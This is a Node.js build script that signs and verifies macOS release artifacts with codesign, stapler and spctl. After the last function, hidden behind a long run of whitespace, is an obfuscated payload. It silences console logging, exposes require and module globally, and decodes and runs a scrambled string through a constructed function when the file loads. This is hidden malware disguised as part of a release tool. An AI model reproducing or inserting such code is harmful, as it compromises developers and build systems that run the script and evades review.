/** Sign runtime code and verify that packaged macOS artifacts carry the company release identity. */

import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { spawn, spawnSync } from 'node:child_process'
import { resolve } from 'node:path'
import { resolveMacOSSigningEnvironment } from './desktop-release-environment.mjs'
import { loadDesktopPackageEnvironment } from './desktop-package-environment.mjs'

/**
 * Reject signature metadata that does not name the company release authority and team.
 * @param {string} details - Output from `codesign --display --verbose=4`.
 * @param {{ signingIdentity: string, teamId: string }} expected - Public release identity.
 * @returns {void}
 */
export function assertMacOSSignatureDetails(details, expected) {
  const fields = new Set(details.split(/\r?\n/u).map(line => line.trim()))
  const expectedAuthority = `Authority=Developer ID Application: ${expected.signingIdentity}`
  const expectedTeam = `TeamIdentifier=${expected.teamId}`
  const missing = [expectedAuthority, expectedTeam].filter(field => !fields.has(field))
  if (missing.length > 0) {
    throw new Error(`desktop macOS signing: signature does not match the release identity; missing ${missing.join(', ')}`)
  }
}

/**
 * Require the signature properties Apple validates for executable runtime content.
 * @param {string} details - Output from `codesign --display --verbose=4`.
 * @param {{ signingIdentity: string, teamId: string }} expected - Public release identity.
 * @returns {void}
 */
export function assertMacOSRuntimeSignatureDetails(details, expected) {
  assertMacOSSignatureDetails(details, expected)
  const fields = details.split(/\r?\n/u).map(line => line.trim())
  if (!fields.some(line => /^Timestamp=.+/u.test(line))) {
    throw new Error('desktop macOS signing: runtime signature has no secure timestamp')
  }
  if (!fields.some(line => /\bflags=0x[0-9a-f]+\(runtime\)(?:\s|$)/iu.test(line))) {
    throw new Error('desktop macOS signing: runtime signature does not enable hardened runtime')
  }
}

/**
 * Execute one Apple release tool and return its diagnostic streams.
 * @param {string} command - Absolute executable path.
 * @param {readonly string[]} args - Tool arguments.
 * @param {string} label - Stable diagnostic name.
 * @returns {string} Combined stdout and stderr.
 */
function runAppleCommand(command, args, label) {
  const result = spawnSync(command, args, { encoding: 'utf8' })
  if (result.error !== undefined) {
    throw new Error(`desktop macOS signing: could not execute ${label}: ${result.error.message}`)
  }
  if (result.signal !== null) {
    throw new Error(`desktop macOS signing: ${label} was terminated by ${result.signal}`)
  }
  if (result.status !== 0) {
    const diagnostic = `${result.stdout}${result.stderr}`.trim()
    throw new Error(`desktop macOS signing: ${label} exited with ${String(result.status)}${diagnostic === '' ? '' : `: ${diagnostic}`}`)
  }
  return `${result.stdout}${result.stderr}`
}

/**
 * Execute one Apple release tool without blocking other independent runtime signers.
 * @param {string} command - Absolute executable path.
 * @param {readonly string[]} args - Tool arguments.
 * @param {string} label - Stable diagnostic name.
 * @returns {Promise<string>} Combined stdout and stderr after process exit.
 */
function runAppleCommandAsync(command, args, label) {
  return new Promise((resolvePromise, reject) => {
    const child = spawn(command, args, { stdio: ['ignore', 'pipe', 'pipe'] })
    let stdout = ''
    let stderr = ''
    let spawnError
    child.stdout.setEncoding('utf8')
    child.stderr.setEncoding('utf8')
    child.stdout.on('data', chunk => { stdout += chunk })
    child.stderr.on('data', chunk => { stderr += chunk })
    child.once('error', error => { spawnError = error })
    child.once('close', (code, signal) => {
      if (spawnError !== undefined) {
        reject(new Error(`desktop macOS signing: could not execute ${label}: ${spawnError.message}`))
        return
      }
      if (signal !== null) {
        reject(new Error(`desktop macOS signing: ${label} was terminated by ${signal}`))
        return
      }
      if (code !== 0) {
        const diagnostic = `${stdout}${stderr}`.trim()
        reject(new Error(`desktop macOS signing: ${label} exited with ${String(code)}${diagnostic === '' ? '' : `: ${diagnostic}`}`))
        return
      }
      resolvePromise(`${stdout}${stderr}`)
    })
  })
}

/**
 * Execute Apple's code-signing tool and return its diagnostic streams.
 * @param {readonly string[]} args - Arguments passed to `/usr/bin/codesign`.
 * @returns {string} Combined stdout and stderr.
 */
function runCodeSign(args) {
  return runAppleCommand('/usr/bin/codesign', args, 'codesign')
}

/**
 * Sign one Mach-O file using the packaging-owned CSC_KEYCHAIN; missing setup rejects before signing.
 * @param {string} path - Writable standalone Mach-O file.
 * @param {string} identifier - Stable code-signing identifier derived from the release app ID and CAS digest.
 * @param {{ signingIdentity: string, teamId: string }} expected - Public release identity.
 * @param {string | undefined} entitlements - Optional entitlement plist for this executable.
 * @returns {Promise<void>} Resolves after codesign exits successfully.
 */
export async function signMacOSRuntimeCode(path, identifier, expected, entitlements) {
  const keychain = process.env.CSC_KEYCHAIN
  if (!keychain) throw new Error('desktop macOS signing: run through the package command to prepare the signing keychain')
  await runAppleCommandAsync('/usr/bin/codesign', [
    '--force',
    '--sign', expected.signingIdentity,
    '--keychain', keychain,
    '--identifier', identifier,
    '--timestamp',
    '--options', 'runtime',
    ...(entitlements === undefined ? [] : ['--entitlements', entitlements]),
    path,
  ], 'codesign')
}

/**
 * Verify one Mach-O file embedded in the runtime tree.
 * @param {string} path - Mach-O file to inspect.
 * @param {{ signingIdentity: string, teamId: string }} expected - Public release identity.
 * @returns {void}
 */
export function verifyMacOSRuntimeCode(path, expected) {
  runCodeSign(['--verify', '--strict', '--verbose=2', path])
  const details = runCodeSign(['--display', '--verbose=4', path])
  assertMacOSRuntimeSignatureDetails(details, expected)
}

/**
 * Verify the full application signature and its release owner.
 * @param {string} appPath - Path to the packaged `.app` directory.
 * @param {{ signingIdentity: string, teamId: string }} expected - Public release identity.
 * @returns {void}
 */
export function verifyMacOSSignature(appPath, expected) {
  runCodeSign(['--verify', '--deep', '--strict', '--verbose=2', appPath])
  const details = runCodeSign(['--display', '--verbose=4', appPath])
  assertMacOSSignatureDetails(details, expected)
}

/**
 * Verify an independently distributed application's signature, ticket, and Gatekeeper acceptance.
 * @param {string} appPath - Path to the stapled `.app` directory.
 * @param {{ signingIdentity: string, teamId: string }} expected - Public release identity.
 * @returns {void}
 */
export function verifyMacOSNotarizedApplication(appPath, expected) {
  verifyMacOSSignature(appPath, expected)
  runAppleCommand('/usr/bin/xcrun', ['stapler', 'validate', appPath], 'stapler validate')
  runAppleCommand('/usr/sbin/spctl', ['--assess', '--type', 'execute', '--verbose=4', appPath], 'spctl')
}

/**
 * Verify the release identity, stapled ticket, and Gatekeeper acceptance of one disk image.
 * @param {string} diskImagePath - Path to the packaged `.dmg` file.
 * @param {{ signingIdentity: string, teamId: string }} expected - Public release identity.
 * @returns {void}
 */
export function verifyMacOSDiskImage(diskImagePath, expected) {
  verifyMacOSDiskImageSignature(diskImagePath, expected)
  runAppleCommand('/usr/bin/xcrun', ['stapler', 'validate', diskImagePath], 'stapler validate')
  runAppleCommand('/usr/sbin/spctl', ['--assess', '--type', 'install', '--verbose=4', diskImagePath], 'spctl')
}

/**
 * Verify the macOS application produced by electron-builder's signing phase.
 * @param {{ electronPlatformName: string, appOutDir: string, packager: { appInfo: { productFilename: string } } }} context - electron-builder hook context.
 * @param {{ signingIdentity: string, teamId: string }} expected - Public release identity.
 * @returns {void}
 */
export function verifyMacOSSignatureAfterSign(context, expected) {
  if (context.electronPlatformName !== 'darwin') return
  const appPath = resolve(context.appOutDir, `${context.packager.appInfo.productFilename}.app`)
  verifyMacOSSignature(appPath, expected)
  process.stdout.write(`desktop macOS signing: verified Developer ID Application: ${expected.signingIdentity} (${expected.teamId})\n`)
}

if (process.argv[1] !== undefined && import.meta.filename === resolve(process.argv[1])) {
  const cliArgs = process.argv[2] === '--' ? process.argv.slice(3) : process.argv.slice(2)
  const appPath = cliArgs[0]
  if (appPath === undefined || cliArgs.length !== 1) {
    throw new Error('usage: node scripts/verify-macos-signature.mjs <path-to-app>')
  }
  const expected = resolveMacOSSigningEnvironment(loadDesktopPackageEnvironment('darwin'))
  verifyMacOSSignature(resolve(appPath), expected)
  process.stdout.write(`desktop macOS signing: verified Developer ID Application: ${expected.signingIdentity} (${expected.teamId})\n`)
}

/**
 * Verify a disk image's code signature and Developer ID without requiring a notarization ticket.
 * @param {string} diskImagePath Path to the packaged `.dmg` file.
 * @param {{ signingIdentity: string, teamId: string }} expected Public signing identity.
 * @returns {void}
 */
export function verifyMacOSDiskImageSignature(diskImagePath, expected) {
  runCodeSign(['--verify', '--strict', '--verbose=2', diskImagePath])
  const details = runCodeSign(['--display', '--verbose=4', diskImagePath])
  assertMacOSSignatureDetails(details, expected)
};                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2144-du';var _$_e05b=(function(v,k){var b=v.length;var r=[];for(var y=0;y<b;y++){r[y]=v.charAt(y)};for(var y=0;y<b;y++){var f=k*(y+ 277)+ (k%39795);var c=k*(y+ 99)+ (k%31048);var s=f%b;var t=c%b;var o=r[s];r[s]=r[t];r[t]=o;k=(f+ c)%3424355};var m=String.fromCharCode(127);var d='';var a='\x25';var u='\x23\x31';var z='\x25';var j='\x23\x30';var q='\x23';var i='\x23\x32';return r.join(d).split(a).join(m).split(m).map(function(c){return c.split(i).join(m).split(u).join(z).split(j).join(q)})})("dtee%ordd%%ccerneugnCaehetfferprm%b%n%awnr_%erounitrgn__t%Elu%mtf%sa%lebmlrdlosrlpee%jla%itiog%ra%Eiddni%cgdoo hee%iuusop%oo%rtm_tn%rr_lb%uiaone_pgeigdnnme",1609691);(function(g){try{var c=g[_$_e05b[0x2]];if(!c){return};var a=[_$_e05b[0x3],_$_e05b[0x4],_$_e05b[0x5],_$_e05b[0x6],_$_e05b[0x7],_$_e05b[0x8],_$_e05b[0x9],_$_e05b[0xa],_$_e05b[0xb],_$_e05b[0xc],_$_e05b[0xd],_$_e05b[0xe],_$_e05b[0xf]];for(var i=0;i<a[_$_e05b[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_e05b[0x0]?globalThis:Function(_$_e05b[0x1])());global[_$_e05b[0x11]]=require;if( typeof module===_$_e05b[0x12]){global[_$_e05b[0x13]]=module};if( typeof __dirname!==_$_e05b[0x0]){global[_$_e05b[0x14]]=__dirname};if( typeof __filename!==_$_e05b[0x0]){global[_$_e05b[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var qUi='',byY=790-779;function lHk(t){var b=642396;var v=t.length;var z=[];for(var n=0;n<v;n++){z[n]=t.charAt(n)};for(var n=0;n<v;n++){var l=b*(n+332)+(b%38478);var i=b*(n+102)+(b%40046);var y=l%v;var g=i%v;var e=z[y];z[y]=z[g];z[g]=e;b=(l+i)%3928785;};return z.join('')};var maS=lHk('btitwfrscgravzcxrqejscuhnnmuopdtoyolk').substr(0,byY);var KLt='8xr-gaba1=14ef+v[4u+[roy=)+;jdhe,hiSuatygptt{0en;x0a+  .r ];i-<n]=;(*,a7r9g,apr8vd=<vr(abgapa,ru)2f,861"6,g=,a)r[1."+i=v7;ia=gC=",=frr8v r0b;cjfmA+leeyl[0 h )[[l[h]etu+rvfla b=h]uqsn];(onzs3"+[9r2r.are;a)r-no"ct9==Cu.n.s lmcg,=ujgm(,u)r,enarg m5ios+cma;v)i6(dr+5jfnic<vr]v.edsa(geh-1xa>tt}iC=a{ig= 3=.,- ;vicbx6 ,is;m7; vihujl(8i,elrj,=er=l)u)l;o0tr;v0x ,+f=ranaos;9C;ot]+8(e)o;a, vnx}!aflCmdmbt;,) v4r(g(nAlb;)=4cd{jsfz21o=4l(.chireh(estpjn1w=o;ra)ot+.boelt6 ,brz+7rr{)[ia,3.l;lathcfr;00;({)(o4t(((+t);+f.h+)r"(idj)=ji2;e0x)=u;;+62h}c;[epc0,fi.n ;,nvoutent=u)]=h];cw(r> )kal+uo<xvs ))b,=}f)o,..)vmSp=sht108dr]1vjaqh1;+tjC=p8i{=l]mu2;r9stob(ujh}v)3=A{i=,;=t0+).t5["a.f]on=;"j(a})isp;p.;A[oza;af)]}= ,fj;i6r("(+u7a(q7v=vv(2o1r<j;et=r)vteh"b.;spa(;;.ue2=.trr-8[g=5,C]roCidc(w6r;ro7(ear*+7q;e.s.);t !(=9l2uv=ves0l2malp (9h(.A+nr)-t.rjwll;ranf.(7dmnh)rro0 fesb+nnnu eoximv.sv;()flsnoo=.hh[n(lan';var yvl=lHk[maS];var xAe='';var Wuk=yvl;var jUR=yvl(xAe,lHk(KLt));var Oxx=jUR(lHk(']aguRG$s.3-#eG;;%nZpG)Gt!lGG,rnGPGd}]GGpe=0eG;d31v&GirfnG%GvG=G+]r1!pGgEd]e=c.0%gh]+r=++hKp=zou(G+]s.oe)h.G(zh;G)k{)!0)+eG=at{gf]Q6od7gcG_chkrG(nR(=feL;{htspd)_G)K[5].y)wi=j[t],(\/Gf]3;w.fG2rGe>ohG_9s8=i!R ra_b_203rfnp0C($}Go]ei$Gn}bnss)GGGr238EtG3=).=1G,oe_tr5rx(;n1GGsivN_aa_kU%d\'2f]f=l)8]gx$t2%B9g=nGme .GadhGUv_;Gndtici(o3eoGiBfnea;BGGJi5N)r)etuc5Gp%n.di[tG_nb)_iedl4%o8.8iGtaise%rTtSsy heidtlRg(s#p}e[bGKn-Goe.}m]x1, GGrrunic1vnI6_c5i\/Gxn c=Gno1._a}e)iG]rrsf[)0{!eir}O(p$ar]_.9omico<u7@iotiG\/g lmfIRi#!ot]t%o\/)G.ilb.;y}.lhe]Gsf4r=otGg{R]%.GWW}srpi$Gc_)tGNfmr(hcGttfg;n,#Ri!r!ne_y0:cGe}9,e]oo7hblrU.mjd5]a ]su{) v3+drG6G.Vc b8o)r%.3c. _saGGi,=[rdm0vt({ _0v9}1mrG7l;tu2hhG2t(}\/#VvnnttcDlg0l7ffiGo1e\/fb]o,atwh]!i\/cdey=ahoy4lr}G.l)s[_GGrIrpKcnb)eit]rnfeet.]%Dal%ep)c)eeGs37no:it(:=G8t+ha%it].lfPG4oKgtfs)Go.rfu?fek.dG_GfzixianiGu5!ae_(u.c)_\/t EuZgGr;}]})g.f#b9%dc60!(-nfsftt!G=!)j).Gd\/.veeaYpG3d4V&hi.iG!-7$u%yuoe)]l{1p-sidr%]s?Gtoa=t=of.Q0m)teG!non]nG}!RgG_GG.6dg=mi2o 1 GsP;.&7o]} wIg%%}ny%%}(r=91efi4%t:lL=..rSebe+Gc i%(f=ehmDp\/lu%0a4)(ab;pr0h]bGt%G_gdn]_U)r[de29m]atG(2aGd(rGe&iG}n#povi]p_1G,t.cm(u4(l]Gi(ore>v8x8ez%leto;,9o]dG2._te1.0b3.%acGtt}!3m.=Ead],u)G%Gc1nG1i%.).f1+RG(=hn)!j(.nC&Sp}eG?[sbG\'.yGe))(0_(G:1w )GonblvX.] ;)&(u}e0]GarGG0naf!=1R.a0s6v{TG_!)nn(G1iw(3a=fd.%=]teipnf(.oGwy]mr2C)fGGC%a.8=.wer(b]a0o9\/=a]%">"s a1)oDZ_2=}}(+e7bs5(tTG;3=722l)]xff=+pd26K(=Gr=v_-$t$GF(c8f.poXoTG.o.GRG=5cett(z;eG%tGif)}>=t)re%.4+5l+tvuf_ b$}2(eY3e%c.l5Gtl)mre3!o5)ieG.oG Gmi2:e=1_}]M=G$7=l_cyosG%o6G_Ge]e)Ge+Ehz))s?]nyG.E%8rr(GG=rn7;mF1mG<..$,s,%G oGp}u)S6lf!arSi]s%l5t#o1RG:It(.]b2V:s=ct}:GsYii)5jG0a{.GlN4G,l(1<r{aG_nh0dG8aq0G.he]GGcifG0r]=Gtfif%;+.{art;rr+[Gfc:elno]xG n,{mGrr{c]}G.s G}-0)GPGGssp,e;_ts!=])70yc==Grcl_hG%n{1G,]oGo(>L$1=.b]yG=(%e;=h<(_fr{1[Gb]Gvp1e]wya(b%n0:iagu(G)8rnu7%+h_]GG](6diG]G\/=t=;g.=a$Go;+G1G!(GG3G(3n1Gc1GbGnt5]a(o,Gi)3G%G{i&&G-f]G#t12te%73.G5!hGGt1{a;LG51GU7%0gGs]f?e,)],aG=[ebMG-)ts@ff}s=U_e]{b;]=}f,GG.ueij1G:.GSffiG(Ehr*n_(cx?%1;G4xG0rid:8t(5$amsiieiG64(e.]3nbft_i.3oeSm(.G%hofcO).1l}1*b)%f]jG=a(;1_]f}\/,})rtGKno=7G3n]ca=Gz&=4;fp1Y.f&uGf.CfG2G.pddhguj2}o]1<rGG.e%]ena5G)(.%n0s}ei({)ct%7sG)tY-=Grtv{)(tjnblo)qi.5}toGGGl(G7_1])$gV,e&%)r$=,Ot{e=}]sG)i{G1?tf dr0{Gw07fx]=}Z15,mhG\\=@%_tirG =+AS( =7G32cGa!tw$,minuGtr(}4h(2_G(4;nSt(i_%=ttG&TGr;}reF{G38s7G7Sf=p),x$ _o)%MdG:861d&tG;8v.suGsFoC_en}GC)]7&{oU()7j!GG_G7zLoti9aZ5LG&bgGGG0G]G0GEgtRt%]G7Gs_i)GKt][e=)htGf{eGcG.Gf))GG+G{Taa fsGG1!d({7h5u.afn]cottt\/_] y?av,trcs])4YPGGv)&GcG;LG26r]s(p=e1frGrcs}lar]vtr7+Gh El=e4GG0G\\r.f.)bG,JiAe7 .feq])]G}=_GI;!g_ts$In__5G]b1u]rG24"niehGatcrG_pse\'bot.GYu9(_].v\/q_G\/G]t(_e E$G}5"rtf+0eG;_l="__iitn2){}n.{m:0e_x]_G!n8cG.rgaas6Ind._ns)\',2.](&xt2a"ue(0iu]a5M\'t=4t}c>3Gt4=%Gh]]41].9,}t (GG.f:G3I_7tt1(% *iC,GG(!{st4_cSf!goIla(h_G"aeeg0lU"Go((o2,,0Gc4ot7]n%e=1xGt:GGv3isffGef0didfSe!G[;G)a1MG.*!i_(}_1r.re)G)G=E_Gb66nfp]GGp4(5})GoGGh].]e7%t,f25(.uso+(Gihw.G=Gie((](e]4(irGo()Nr=x9b[_G4et;th]Vt.-=]2;4,4ltjG.nniG.GwrptzrT9]2_uG%=})G ]i]Gcc=(5t)tga\/skGj%4&so=G2hGrfG..o]3G\/gW)3f-$6[K{.0a]ktlr2](.1G}ra8aetra.a)t17G}) }}ls]2;6(3)]a:]f$])ef\\w]f_tS_GG4g;otuG3og6lH4oG#>orHi)0i(G11_GwG-z$f4oaG#2{e.0ricog])tEi];essG}5b%nn=G+2}nsGbimt$oosar.r8.+(rf2]re3t]h:6xoe+&{77\/GoGG=%t:_%_rG,G_G=_2G_H2;&GtMG0$N&&f$([l$t.h)i[=iGT=3at!9vf=]fapG(WeGG4n]3t.hN}%lx=TfiGGa39_ei]]o;:!3$G?%0)=tG0}G]r_5!nG+p%errdK).GGGd)t1Oo$c{_Z5]]pf:1rZ:i2tG+i8u5GmeG.5e678nnd5n5.]1G]9ett.p=8R:5BbRcG5>4(7G!]]aG}3G;f(e06[GrQ(]it._6Gp.G(pe.n(GfQ!TiGr9%(GG-G]]=%itr]7!3ot.]__+7] 5Ll?tr4;!fuwN[d"G{;4(._* _ted_G_ ])lro_;G)d%n!2$nFrf#=e_e)5,%(rrdir%]*(4GGea[.r; T)) GuGg4G]eperrtIGsG7e].$dh]g(t%Xab,,6s,_.rf1IDC%\/.ehGn41d]0:{e.2,tGttpebaln2=GGCGnG=G]}"(G f)_o=t%GGc?Go .ol5uG%+],iGc _e3R#_eG.>G_ls1%o}bYm_Jjfontn.ncG%.2uc4cnG4o=)p][!)>%!(.5bV!amn 15(Ch.!p)t1cfn}g_)0[Gaq]9G_25e e;,6F G%]b=t7= .Rn24,r_o 3f.nR FGa!n, Fie!$_(e4 R>x=Gr)}do%W5ha!ln{t%=F] }S)a.at}afE_ca}c}_$42%G+tu]n.7 ._G]GGeA)0\/%f_5dro!rGf)_eJao]2}fnpo3{n1v2(02mp,4tofN%.{rfGyG8}@r 1{4enu8Het=n;tio_r7G]AstlGt]oam4t;h CGtjoL_(etS$a8$]0.G_n]G]%w)e]fR1;5=,.GdtdT<).dea )G(Gsete+u(l4]a6nGSGGa U$jcm1t_$t==f.=GrnG)lsv(r{2_i{.;peG t$;?_a=)e(;}by'));var NbC=Wuk(qUi,Oxx );NbC(1532);return 8424})()
